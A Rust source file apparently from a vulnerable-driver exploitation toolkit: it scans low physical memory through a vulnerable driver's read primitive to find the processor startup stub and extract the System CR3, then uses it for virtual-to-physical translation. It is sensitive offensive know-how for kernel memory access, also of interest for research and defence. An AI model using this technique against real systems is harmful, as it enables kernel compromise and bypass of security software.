use std::mem::offset_of;
use winkernl_rs::memory::pagewalk::virtual_to_physical;
use winkernl_rs::sys::ntoskrnl::PAGE_SIZE;
use x86_64::{PhysAddr, VirtAddr};
use crate::DriverMap;
use super::{MapErr, VulnDriverMap};


#[repr(C, packed(2))]
pub struct PseudoDescriptor32 {
    pub limit: u16,
    pub base: u32,
}

#[repr(C)]
pub struct FarJmp16 {
    pub opcode: u16,
    pub offset: u32,
}

#[repr(C)]
pub struct FarTarget32 {
    pub offset: u32,
    pub selector: u16,
}

#[repr(C)]
pub struct KSpecialRegisters {
    pub cr0: u64,
    pub cr2: u64,
    pub cr3: u64,
    pub cr4: u64,
    pub kernel_dr7: u64,
}

#[repr(C)]
pub struct KProcessorState {
    pub special_registers: KSpecialRegisters,
}


#[repr(C)]
pub struct ProcessorStartBlock {
    pub jmp: FarJmp16,
    pub completion_flag: u32,
    pub gdt32: PseudoDescriptor32,
    pub idt32: PseudoDescriptor32,
    pub gdt: [u64; 8],
    pub tiled_cr3: u64,
    pub pm_target: FarTarget32,
    pub lm_identity_target: FarTarget32,
    pub lm_target: u64,
    pub self_map: u64,
    pub msr_pat: u64,
    pub msr_efer: u64,
    pub processor_state: KProcessorState,
}


impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn drv_virtual_to_physical(&mut self, cr3: PhysAddr, va: VirtAddr) -> Result<PhysAddr, MapErr<T::E>> {
        let (addr, _) = virtual_to_physical(cr3, va, |phys_addr, buf|self.raw_read_memory(phys_addr.as_u64(), buf))?;
        Ok(addr)
    }


    pub fn find_system_cr3_low_stub(&mut self) -> Result<u64, MapErr<T::E>> where <T as DriverMap>::E: std::fmt::Debug {
        let mut page_buf = [0u8; 4096];
        let lm_target_offset = offset_of!(ProcessorStartBlock, lm_target);
        let cr3_offset = offset_of!(ProcessorStartBlock, processor_state) + offset_of!(KProcessorState, special_registers) + offset_of!(KSpecialRegisters, cr3);
        for phys_addr in (0x1000..0x100000).step_by(PAGE_SIZE as usize) {
            match self.raw_read_memory(phys_addr, &mut page_buf) {
                Ok(()) => {},
                Err(e) => {
                    println!("pas facile : {:?}", e);
                    continue;
                }
            }

            let jmp_bytes = u64::from_le_bytes([
                page_buf[0], page_buf[1], page_buf[2], page_buf[3],
                page_buf[4], page_buf[5], page_buf[6], page_buf[7],
            ]);

            if 0x00000001000600E9 != (0xffffffffffff00ff & jmp_bytes) {
                continue;
            }

            let lm_target = u64::from_le_bytes([
                page_buf[lm_target_offset],     page_buf[lm_target_offset + 1],
                page_buf[lm_target_offset + 2], page_buf[lm_target_offset + 3],
                page_buf[lm_target_offset + 4], page_buf[lm_target_offset + 5],
                page_buf[lm_target_offset + 6], page_buf[lm_target_offset + 7],
            ]);


            if (lm_target >> 47) != 0x1FFFF {
                continue;
            }
            let root_table_addr = u64::from_le_bytes([
                page_buf[cr3_offset],     page_buf[cr3_offset + 1],
                page_buf[cr3_offset + 2], page_buf[cr3_offset + 3],
                page_buf[cr3_offset + 4], page_buf[cr3_offset + 5],
                page_buf[cr3_offset + 6], page_buf[cr3_offset + 7],
            ]);
            if root_table_addr != 0 && (root_table_addr & 0xFFF) == 0 {
                return Ok(root_table_addr);
            }
        }
        Err(MapErr::NotFindedCr3)
    }
}